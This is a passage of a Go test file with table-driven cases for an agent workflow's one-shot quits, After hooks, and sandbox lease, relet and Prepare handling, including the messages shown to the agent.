			edit:         oneShot,
			replies:      []*agentv1.CallModelOutput{reply("", finish("first")), reply("", finish("done"))},
			gateExits:    map[string][]int32{"make test": {0, 0}, "make lint": {0, 0}},
			wantSaid:     map[int][]string{1: {"Your finish was refused:\nnotes.md is empty"}},
			wantResult:   finished("done"),
			wantSteps:    []string{"after", "after", "release sb-1"},
			wantComplete: true,
		},
		{
			name: "success - a one-shot quit stands though After refuses every quit, and completes",
			edit: func(op *testOperant) {
				op.OneShot = true
				op.After = func(workflow.Context, *agentv1.Task, *Result[*agentv1.Instructions], *sandboxv1.Handle) error {
					steps = append(steps, "after")
					return temporal.NewNonRetryableApplicationError("cannot post a quit", "Refused", nil)
				}
			},
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "blocked"}`))},
			wantResult:   &operantv1.Result{Quit: "blocked"},
			wantSteps:    []string{"after", "release sb-1"},
			wantComplete: true,
		},
		{
			name: "success - a one-shot quit sets its Result only once After has run",
			edit: func(op *testOperant) {
				op.OneShot = true
				op.After = func(ctx workflow.Context, _ *agentv1.Task, _ *Result[*agentv1.Instructions], _ *sandboxv1.Handle) error {
					return workflow.Sleep(ctx, 2*time.Hour)
				}
			},
			toolsMock: func(env *testsuite.TestWorkflowEnvironment, _ *sandboxmocks.MockCommandsActivities) {
				env.RegisterDelayedCallback(func() {
					var result *operantv1.Result
					if value, err := env.QueryWorkflow(GetResultQueryName); err != nil || value.Get(&result) != nil || result != nil {
						t.Errorf("during After, GetResult answers %v and %v", result, err)
					}
				}, time.Hour)
			},
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "blocked"}`))},
			wantResult:   &operantv1.Result{Quit: "blocked"},
			wantComplete: true,
		},
		{
			name: "success - a one-shot whose lease is lost once After has set its Result completes without a relet",
			edit: func(op *testOperant) {
				op.OneShot = true
				op.After = func(ctx workflow.Context, _ *agentv1.Task, _ *Result[*agentv1.Instructions], _ *sandboxv1.Handle) error {
					_ = workflow.Sleep(ctx, 2*time.Hour) //nolint:errcheck // a cancelled sleep ends this After the same as a finished one
					steps = append(steps, "after")
					return nil
				}
			},
			replies:      []*agentv1.CallModelOutput{reply("", finish("done"))},
			gateExits:    map[string][]int32{"make test": {0}, "make lint": {0}},
			closedAt:     time.Hour,
			closed:       "sb-1",
			wantLost:     1,
			wantResult:   finished("done"),
			wantSteps:    []string{"after"},
			wantComplete: true,
		},
		{
			name: "success - a run resumed one-shot completes on its stop, though the definition is no longer one-shot",
			resume: &operantv1.Resume{
				Agent: &agentv1.State{Provider: "test", Model: "claude-test", Tools: definition().Agent.Offered(),
					Context: &agentv1.Context{Messages: []*agentv1.Message{{Role: "system", Content: "You are an author."}}}},
				Entries: []*operantv1.Entry{message("resumed")},
				Lease:   &sandboxv1.Lease{SandboxId: "sb-1", TaskQueue: "sandbox-sb-1", Expiry: timestamppb.New(start), RenewBefore: durationpb.New(5 * time.Minute)},
				OneShot: true,
			},
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "blocked"}`))},
			wantResult:   &operantv1.Result{Quit: "blocked"},
			wantComplete: true,
		},
		{
			name: "success - a run resumed one-shot with its Result set and no lease completes at once",
			resume: &operantv1.Resume{
				Agent:   &agentv1.State{Provider: "test", Model: "claude-test"},
				Entries: []*operantv1.Entry{message("late")},
				Result:  &operantv1.Result{Quit: "first"},
				OneShot: true,
			},
			wantResult:   &operantv1.Result{Quit: "first"},
			wantComplete: true,
		},
		{
			name: "success - After reads a one-shot quit's reason, and no output or artifacts",
			edit: func(op *testOperant) {
				op.OneShot = true
				op.After = func(_ workflow.Context, _ *agentv1.Task, result *Result[*agentv1.Instructions], _ *sandboxv1.Handle) error {
					steps = append(steps, fmt.Sprintf("after %q %v %v", result.Quit, result.Output, result.Artifacts))
					return nil
				}
			},
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "blocked"}`))},
			wantResult:   &operantv1.Result{Quit: "blocked"},
			wantSteps:    []string{`after "blocked" <nil> []`, "release sb-1"},
			wantComplete: true,
		},
		{
			name:          "success - a one-shot run started before one-shot-completes quits as one not one-shot, and continues as new",
			edit:          oneShot,
			beforeOneShot: true,
			replies:       []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "blocked"}`))},
			wantResult:    &operantv1.Result{Quit: "blocked"},
			wantSteps:     []string{"release sb-1"},
		},
		{
			name:             "success - a Message after the release leases a new sandbox, prepares it again, and clears the Session but the ledger, which continues as new holding both sandboxes' calls",
			beforeModelCalls: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "cd src"}`)),
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("c2", "run", `{"command": "pwd"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "cd src"}})).
					Return(&sandboxv1.RunResult{Process: "p1", Cursor: 3, Cwd: "/workspace/src"}, nil).Once()
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "pwd"}})).
					Run(func(ctx context.Context, _ *sandboxv1.RunInput) {
						if got := activity.GetInfo(ctx).TaskQueue; got != "sandbox-sb-2" {
							t.Errorf("ran pwd on %q", got)
						}
					}).
					Return(&sandboxv1.RunResult{Process: "p2", Output: "/workspace"}, nil).Once()
			},
			after:        time.Hour,
			wantSaid:     map[int][]string{2: {"This is a new sandbox: the last was released, or had closed, and what you left in it is gone. Prepare ran again.\n\nMessage from alice:\nonce more"}},
			wantResult:   &operantv1.Result{Quit: "second"},
			wantRelets:   1,
			wantToolsets: [][]string{{"command"}, {"command"}},
			wantSteps:    []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2"},
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				want := session(&agentv1.WorkingDirectory{}, &agentv1.Cursors{Cursors: map[string]int64{"p2": 0}})
				want[LedgerKey] = wrapped(ranCdThenPwd)
				if got := r.GetAgent().GetSession(); !maps.EqualFunc(got, want, sameAny) || r.GetLease() != nil {
					t.Errorf("resume carries session %v and lease %v", got, r.GetLease())
				}
			},
		},
		{
			name:             "success - a Message after the release leases the released sandbox again: no new sandbox, no Prepare, the Session kept, told it is the same sandbox",
			beforeModelCalls: true,
			warm:             true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "cd src"}`)),
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("c2", "run", `{"command": "pwd"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "cd src"}})).
					Return(&sandboxv1.RunResult{Process: "p1", Cursor: 3, Cwd: "/workspace/src"}, nil).Once()
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "pwd"}, Cwd: "/workspace/src"})).
					Run(func(ctx context.Context, _ *sandboxv1.RunInput) {
						if got := activity.GetInfo(ctx).TaskQueue; got != "sandbox-sb-1" {
							t.Errorf("ran pwd on %q", got)
						}
					}).
					Return(&sandboxv1.RunResult{Process: "p2", Output: "/workspace"}, nil).Once()
			},
			after:         time.Hour,
			wantSaid:      map[int][]string{2: {"This is the same sandbox you left: your files and working directory stand.\n\nMessage from alice:\nonce more"}},
			wantWakes:     []string{"warm"},
			notSaid:       "This is a new sandbox",
			extraReleases: 1,
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				want := session(&agentv1.WorkingDirectory{}, &agentv1.Cursors{Cursors: map[string]int64{"p1": 3, "p2": 0}})
				want[LedgerKey] = wrapped(ranCdThenPwd)
				if got := r.GetAgent().GetSession(); !maps.EqualFunc(got, want, sameAny) || r.GetLease() != nil {
					t.Errorf("resume carries session %v and lease %v", got, r.GetLease())
				}
			},
			wantResult: &operantv1.Result{Quit: "second"},
			wantRelets: 0,
			wantSteps:  []string{"prepare sb-1", "release sb-1", "release sb-1"},
		},
		{
			name: "success - a warm relet of an Operant with PrepareWarm runs Prepare again on the released sandbox, and says so",
			warm: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
				op.PrepareWarm = true
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:         time.Hour,
			wantSaid:      map[int][]string{1: {"This is the same sandbox you left: your files and working directory stand. Prepare ran again.\n\nMessage from alice:\nonce more"}},
			wantWakes:     []string{"warm"},
			extraReleases: 1,
			wantResult:    &operantv1.Result{Quit: "second"},
			wantSteps:     []string{"prepare sb-1", "release sb-1", "prepare sb-1", "release sb-1"},
		},
		{
			name: "success - a warm relet whose rerun Prepare fails releases the sandbox and sleeps, and the next Message prepares a new one",
			warm: true,
			edit: func(op *testOperant) {
				prepared := 0
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					if prepared++; prepared == 2 {
						return temporal.NewApplicationError("clone failed", "PrepareBroke")
					}
					return nil
				}
				op.PrepareWarm = true
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:         time.Hour,
			again:         2 * time.Hour,
			extraReleases: 1,
			wantSaid:      map[int][]string{1: {slept("clone failed"), "This is a new sandbox", "Prepare ran again."}},
			notSaid:       "This is the same sandbox",
			wantWakes:     []string{"new"},
			wantRelets:    1,
			wantResult:    &operantv1.Result{Quit: "second"},
			wantSteps:     []string{"prepare sb-1", "release sb-1", "prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2"},
		},
		{
			name: "success - a run started before warm-prepare relets warm without running Prepare again, though PrepareWarm holds",
			warm: true, beforePrepareWarm: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
				op.PrepareWarm = true
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:         time.Hour,
			wantSaid:      map[int][]string{1: {"This is the same sandbox you left: your files and working directory stand.\n\nMessage from alice:\nonce more"}},
			wantWakes:     []string{"warm"},
			extraReleases: 1,
			wantResult:    &operantv1.Result{Quit: "second"},
			wantSteps:     []string{"prepare sb-1", "release sb-1", "release sb-1"},
		},
		{
			name: "success - a warm relet whose Sandbox workflow has closed leases a new sandbox, as before",
			warm: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "cd src"}`)),
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("c2", "run", `{"command": "pwd"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "cd src"}})).
					Return(&sandboxv1.RunResult{Process: "p1", Cursor: 3, Cwd: "/workspace/src"}, nil).Once()
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "pwd"}})).
					Run(func(ctx context.Context, _ *sandboxv1.RunInput) {
						if got := activity.GetInfo(ctx).TaskQueue; got != "sandbox-sb-2" {
							t.Errorf("ran pwd on %q", got)
						}
					}).
					Return(&sandboxv1.RunResult{Process: "p2", Output: "/workspace"}, nil).Once()
			},
			after:      time.Hour,
			goneAt:     2,
			wantSaid:   map[int][]string{2: {"This is a new sandbox: the last was released, or had closed, and what you left in it is gone. Prepare ran again."}},
			wantWakes:  []string{"new"},
			wantResult: &operantv1.Result{Quit: "second"},
			wantRelets: 1,
			wantSteps:  []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2"},
		},
		{
			name: "success - a warm relet denied as SandboxClosed leases a new sandbox, as before",
			warm: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "cd src"}`)),
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("c2", "run", `{"command": "pwd"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "cd src"}})).
					Return(&sandboxv1.RunResult{Process: "p1", Cursor: 3, Cwd: "/workspace/src"}, nil).Once()
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "pwd"}})).
					Run(func(ctx context.Context, _ *sandboxv1.RunInput) {
						if got := activity.GetInfo(ctx).TaskQueue; got != "sandbox-sb-2" {
							t.Errorf("ran pwd on %q", got)
						}
					}).
					Return(&sandboxv1.RunResult{Process: "p2", Output: "/workspace"}, nil).Once()
			},
			after:       time.Hour,
			deniedAt:    2,
			deniedCause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED,
			wantSaid:    map[int][]string{2: {"This is a new sandbox: the last was released, or had closed, and what you left in it is gone. Prepare ran again."}},
			wantResult:  &operantv1.Result{Quit: "second"},
			wantRelets:  1,
			wantSteps:   []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2"},
		},
		{
			name: "success - a warm relet with no grant in a minute releases the old lease and leases a new sandbox, as before",
			warm: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "cd src"}`)),
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("c2", "run", `{"command": "pwd"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "cd src"}})).
					Return(&sandboxv1.RunResult{Process: "p1", Cursor: 3, Cwd: "/workspace/src"}, nil).Once()
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "pwd"}})).
					Run(func(ctx context.Context, _ *sandboxv1.RunInput) {
						if got := activity.GetInfo(ctx).TaskQueue; got != "sandbox-sb-2" {
							t.Errorf("ran pwd on %q", got)
						}
					}).
					Return(&sandboxv1.RunResult{Process: "p2", Output: "/workspace"}, nil).Once()
			},
			after:         time.Hour,
			unansweredAt:  2,
			extraReleases: 1,
			wantSaid:      map[int][]string{2: {"This is a new sandbox: the last was released, or had closed, and what you left in it is gone. Prepare ran again."}},
			wantResult:    &operantv1.Result{Quit: "second"},
			wantRelets:    1,
			wantSteps:     []string{"prepare sb-1", "release sb-1", "release sb-1", "prepare sb-2", "release sb-2"},
		},
		{
			name: "success - a warm relet's grant that comes after the minute is released when read, and a new sandbox is leased",
			warm: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("c1", "run", `{"command": "cd src"}`)),
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("c2", "run", `{"command": "pwd"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			toolsMock: func(_ *testsuite.TestWorkflowEnvironment, commands *sandboxmocks.MockCommandsActivities) {
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "cd src"}})).
					Return(&sandboxv1.RunResult{Process: "p1", Cursor: 3, Cwd: "/workspace/src"}, nil).Once()
				commands.EXPECT().Run(mock.Anything, equals(&sandboxv1.RunInput{Args: &sandboxv1.RunArgs{Command: "pwd"}})).
					Run(func(ctx context.Context, _ *sandboxv1.RunInput) {
						if got := activity.GetInfo(ctx).TaskQueue; got != "sandbox-sb-2" {
							t.Errorf("ran pwd on %q", got)
						}
					}).
					Return(&sandboxv1.RunResult{Process: "p2", Output: "/workspace"}, nil).Once()
			},
			after:         time.Hour,
			assignAfter:   map[int]time.Duration{2: 3 * time.Minute},
			grantAfter:    map[int]time.Duration{2: 90 * time.Second},
			extraReleases: 2,
			wantSaid:      map[int][]string{2: {"This is a new sandbox: the last was released, or had closed, and what you left in it is gone. Prepare ran again."}},
			wantResult:    &operantv1.Result{Quit: "second"},
			wantRelets:    1,
			wantSteps:     []string{"prepare sb-1", "release sb-1", "release sb-1", "release sb-1", "prepare sb-2", "release sb-2"},
		},
		{
			name: "success - a renewal in flight at the release answers neither the new lease nor a renewal",
			edit: func(op *testOperant) {
				op.Prepare = func(ctx workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					if steps = append(steps, "prepare "+sandbox.GetSandboxId()); len(steps) == 1 {
						return workflow.Sleep(ctx, 11*time.Minute)
					}
					return nil
				}
			},
			// sb-1's renewal is due at 10m and answered at 12m, after its
			// release at 11m and while sb-2's lease, asked at 11m30s, waits
			// until 13m30s.
			leaseFor:   15 * time.Minute,
			grantAfter: map[int]time.Duration{2: 2 * time.Minute, 3: 2 * time.Minute},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:             11*time.Minute + 30*time.Second,
			wantResult:        &operantv1.Result{Quit: "second"},
			wantLeaseRequests: 3,
			wantRelets:        1,
			wantSteps:         []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2"},
		},
		{
			name: "success - a stale grant landing after the new lease's grant answers none of its renewals",
			edit: func(op *testOperant) {
				op.Prepare = func(ctx workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return workflow.Sleep(ctx, 11*time.Minute)
				}
			},
			// sb-1's renewal is due at 10m and answered at 14m, after its
			// release at 11m and sb-2's grant at 11m30s. sb-2's renewal, due
			// at 21m30s, waits past that stale grant for its own.
			leaseFor:   15 * time.Minute,
			grantAfter: map[int]time.Duration{2: 4 * time.Minute},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:             11*time.Minute + 30*time.Second,
			wantResult:        &operantv1.Result{Quit: "second"},
			wantLeaseRequests: 4,
			wantRelets:        1,
			wantSteps:         []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2"},
		},
		{
			name:       "success - a relet denied sleeps with its Result, and the next Message tells the Agent and leases again",
			replies:    []*agentv1.CallModelOutput{reply("", finish("first")), reply("", call("q", "quit", `{"reason": "again"}`))},
			gateExits:  map[string][]int32{"make test": {0}, "make lint": {0}},
			after:      time.Hour,
			deniedAt:   2,
			again:      2 * time.Hour,
			wantSaid:   map[int][]string{1: {"This is a new sandbox: the last was released, or had closed, and what you left in it is gone.\n\nMessage from alice:\nonce more\n\n" + slept("sandbox lease denied: denied") + "\n\nMessage from alice:\nagain"}},
			wantRelets: 2,
			wantResult: &operantv1.Result{Quit: "again"},
		},
		{
			name: "success - a relet whose Prepare fails sleeps with its Result, and the next Message prepares a new sandbox",
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					if steps = append(steps, "prepare "+sandbox.GetSandboxId()); sandbox.GetSandboxId() == "sb-2" {
						return temporal.NewApplicationError("clone failed", "PrepareBroke")
					}
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:      time.Hour,
			again:      2 * time.Hour,
			wantSaid:   map[int][]string{1: {slept("clone failed"), "Prepare ran again."}},
			wantRelets: 2,
			wantResult: &operantv1.Result{Quit: "second"},
			wantSteps:  []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2", "prepare sb-3", "release sb-3"},
		},
		{
			name: "success - a warm run's relet whose Prepare fails leaves no sandbox to relet warm, and the next Message prepares a new one",
			warm: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					if steps = append(steps, "prepare "+sandbox.GetSandboxId()); sandbox.GetSandboxId() == "sb-2" {
						return temporal.NewApplicationError("clone failed", "PrepareBroke")
					}
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:       time.Hour,
			deniedAt:    2,
			deniedCause: sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED,
			again:       2 * time.Hour,
			wantSaid:    map[int][]string{1: {slept("clone failed"), "This is a new sandbox", "Prepare ran again."}},
			notSaid:     "This is the same sandbox",
			wantWakes:   []string{"new"},
			wantRelets:  2,
			wantResult:  &operantv1.Result{Quit: "second"},
			wantSteps:   []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2", "prepare sb-3", "release sb-3"},
		},
		{
			name: "success - a warm run's relet whose lease is never granted leaves no sandbox to relet warm, and the next Message prepares a new one",
			warm: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					steps = append(steps, "prepare "+sandbox.GetSandboxId())
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:        time.Hour,
			deniedAt:     2,
			deniedCause:  sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED,
			unansweredAt: 3,
			again:        2 * time.Hour,
			wantSaid:     map[int][]string{1: {slept("sandbox lease timed out: no answer to the lease request"), "This is a new sandbox", "Prepare ran again."}},
			notSaid:      "This is the same sandbox",
			wantWakes:    []string{"new"},
			wantRelets:   2,
			wantResult:   &operantv1.Result{Quit: "second"},
			wantSteps:    []string{"prepare sb-1", "release sb-1", "release sb-2", "prepare sb-3", "release sb-3"},
		},
		{
			name: "success - a run started before warm-needs-prepare relets warm the sandbox whose Prepare failed, as its history records",
			warm: true, beforePrepared: true,
			edit: func(op *testOperant) {
				op.Prepare = func(_ workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					if steps = append(steps, "prepare "+sandbox.GetSandboxId()); sandbox.GetSandboxId() == "sb-2" {
						return temporal.NewApplicationError("clone failed", "PrepareBroke")
					}
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:         time.Hour,
			deniedAt:      2,
			deniedCause:   sandboxv1.DenyCause_DENY_CAUSE_SANDBOX_CLOSED,
			again:         2 * time.Hour,
			extraReleases: 1,
			wantSaid:      map[int][]string{1: {slept("clone failed"), "This is the same sandbox"}},
			wantWakes:     []string{"warm"},
			wantRelets:    1,
			wantResult:    &operantv1.Result{Quit: "second"},
			wantSteps:     []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2", "release sb-2"},
		},
		{
			name: "success - a Message during a failing relet retries it at once",
			edit: func(op *testOperant) {
				op.Prepare = func(ctx workflow.Context, _ *agentv1.Task, sandbox *sandboxv1.Handle) error {
					if steps = append(steps, "prepare "+sandbox.GetSandboxId()); sandbox.GetSandboxId() == "sb-2" {
						if err := workflow.Sleep(ctx, 10*time.Minute); err != nil {
							return err
						}
						return temporal.NewApplicationError("clone failed", "PrepareBroke")
					}
					return nil
				}
			},
			replies: []*agentv1.CallModelOutput{
				reply("", call("q1", "quit", `{"reason": "first"}`)),
				reply("", call("q2", "quit", `{"reason": "second"}`)),
			},
			after:      time.Hour,
			again:      time.Hour + 5*time.Minute,
			wantSaid:   map[int][]string{1: {"Message from alice:\nonce more\n\nMessage from alice:\nagain\n\n" + slept("clone failed")}},
			wantRelets: 2,
			wantResult: &operantv1.Result{Quit: "second"},
			wantSteps:  []string{"prepare sb-1", "release sb-1", "prepare sb-2", "release sb-2", "prepare sb-3", "release sb-3"},
		},
		{
			name:       "success - a relet denied with no Message after continues as new, its input held and its Result kept",
			replies:    []*agentv1.CallModelOutput{reply("", finish("first"))},
			gateExits:  map[string][]int32{"make test": {0}, "make lint": {0}},
			after:      time.Hour,
			deniedAt:   2,
			wantRelets: 1,
			wantResult: finished("first"),
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				want := []*operantv1.Entry{message("once more"), feedbackEntry(slept("sandbox lease denied: denied"))}
				if !r.GetHeld() || !slices.EqualFunc(r.GetEntries(), want, sameEntry) || r.GetLease() != nil || r.GetPhase() != operantv1.Phase_PHASE_ASLEEP {
					t.Errorf("resume carries held %v, entries %v, lease %v and phase %v", r.GetHeld(), r.GetEntries(), r.GetLease(), r.GetPhase())
				}
			},
		},
		{
			name: "success - a run resumed holding its inbox sleeps until a Message",
			resume: &operantv1.Resume{
				Agent: &agentv1.State{Provider: "test", Model: "claude-test", Tools: definition().Agent.Offered(),
					Context: &agentv1.Context{Messages: []*agentv1.Message{{Role: "system", Content: "You are an author."}}}},
				Entries: []*operantv1.Entry{message("held")},
				Held:    true,
				Result:  &operantv1.Result{Quit: "first"},
			},
			wantResult: &operantv1.Result{Quit: "first"},
			wantResume: func(t *testing.T, r *operantv1.Resume) {
				if !r.GetHeld() || len(r.GetEntries()) != 1 {
					t.Errorf("resume carries held %v and entries %v", r.GetHeld(), r.GetEntries())
				}
			},
		},
		{
			name:        "success - a deny naming a released sandbox answers nothing, and the relet takes its grant",
			replies:     []*agentv1.CallModelOutput{reply("", call("q1", "quit", `{"reason": "first"}`)), reply("", call("q2", "quit", `{"reason": "second"}`))},
			after:       time.Hour,
			staleDenyAt: 2,
			grantAfter:  map[int]time.Duration{2: time.Minute},
			wantRelets:  1,
			wantResult:  &operantv1.Result{Quit: "second"},
		},
		{
			name: "success - a non-retryable failure of an activity After calls is feedback",
			edit: func(op *testOperant) {
				op.After = func(ctx workflow.Context, _ *agentv1.Task, result *Result[*agentv1.Instructions], sandbox *sandboxv1.Handle) error {
					steps = append(steps, "after")
					_, err := handle.Get(ctx, sandbox, result.Artifacts[0])
					return err
				}
			},
			toolsMock: func(env *testsuite.TestWorkflowEnvironment, _ *sandboxmocks.MockCommandsActivities) {
				gets := 0
				sandboxv1.RegisterGetFileActivity(env, func(context.Context, *sandboxv1.GetFileInput) (*sandboxv1.GetFileResult, error) {
					if gets++; gets == 1 {
						return nil, temporal.NewNonRetryableApplicationError("/work/notes.md is 2000000 bytes, over the 1048576 a file may move", "CODE_OUT_OF_RANGE", nil)
					}
					return &sandboxv1.GetFileResult{Data: []byte("notes")}, nil
				})
			},
			replies:    []*agentv1.CallModelOutput{reply("", finish("first")), reply("", finish("done"))},
			gateExits:  map[string][]int32{"make test": {0, 0}, "make lint": {0, 0}},
			wantSaid:   map[int][]string{1: {"Your finish was refused:\n/work/notes.md is 2000000 bytes, over the 1048576 a file may move"}},
			wantResult: finished("done"),
			wantSteps:  []string{"after", "after", "release sb-1"},
		},
		{
			name:             "success - a run resumed asleep without a lease leases a new sandbox for its inbox",
			beforeModelCalls: true,
			resume: &operantv1.Resume{
				Agent: &agentv1.State{Provider: "test", Model: "claude-test", Tools: definition().Agent.Offered(), Session: left,
					Context: &agentv1.Context{Messages: []*agentv1.Message{{Role: "system", Content: "You are an author."}}}},
				Entries: []*operantv1.Entry{message("resumed")},
			},
			replies:      []*agentv1.CallModelOutput{reply("", call("q", "quit", `{"reason": "read"}`))},
			wantSaid:     map[int][]string{0: {"This is a new sandbox", "Message from alice:\nresumed"}},
			wantWakes:    []string{"new"},
			wantTimed:    []bool{false},
			wantResult:   &operantv1.Result{Quit: "read"},
			wantRelets:   1,
			wantToolsets: [][]string{{"command"}},
